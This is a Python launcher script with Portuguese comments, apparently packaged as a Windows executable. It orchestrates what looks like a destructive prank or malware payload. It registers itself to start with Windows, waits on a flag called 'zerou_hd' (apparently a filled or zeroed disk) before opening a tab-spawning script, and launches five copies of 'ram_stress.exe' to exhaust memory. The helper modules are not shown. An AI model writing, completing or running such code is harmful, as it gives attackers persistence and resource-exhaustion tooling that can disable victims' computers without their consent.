import subprocess
import scripts.compress_decompress as compress_decompress
import sys
import os
import threading

pasta = getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__)))

tab_open = os.path.join(pasta, "tab_open.py")
ram_stress = os.path.join(pasta, "ram_stress.exe")

# 1. Configurar inicialização do Windows
try:
    compress_decompress.iniciar_com_windows()
except Exception as erro:
    print(f"Erro ao configurar inicialização: {erro}")

# 2. Compactar primeiro
compress_decompress.compactar()

# 3. Monitorar zerou_hd
def monitorar():
    while not compress_decompress.zerou_hd:
        threading.Event().wait(0.1)

    subprocess.Popen([sys.executable, tab_open])

threading.Thread(target=monitorar, daemon=True).start()

# 4. Descompactar
compress_decompress.descompactar(compress_decompress.dados)

# 5. Abrir os executáveis C
for i in range(5):
    subprocess.Popen([ram_stress])